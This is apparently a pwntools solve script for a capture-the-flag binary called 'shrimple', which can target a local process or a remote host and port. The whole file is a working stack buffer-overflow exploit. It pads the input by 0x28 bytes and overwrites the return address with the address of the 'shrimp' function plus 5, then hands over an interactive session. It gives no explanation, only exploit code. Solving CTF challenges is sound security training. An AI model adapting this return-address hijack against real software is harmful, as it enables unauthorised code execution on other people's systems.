from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./shrimple"
exe = ELF(_path)
_arch = 64
context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    for i in range(3):
        _op('>> ', b'a' * (0x28 - i) + p(exe.sym['shrimp'] + 5) + b'\n')
    check()

if __name__ == "__main__":
    main()
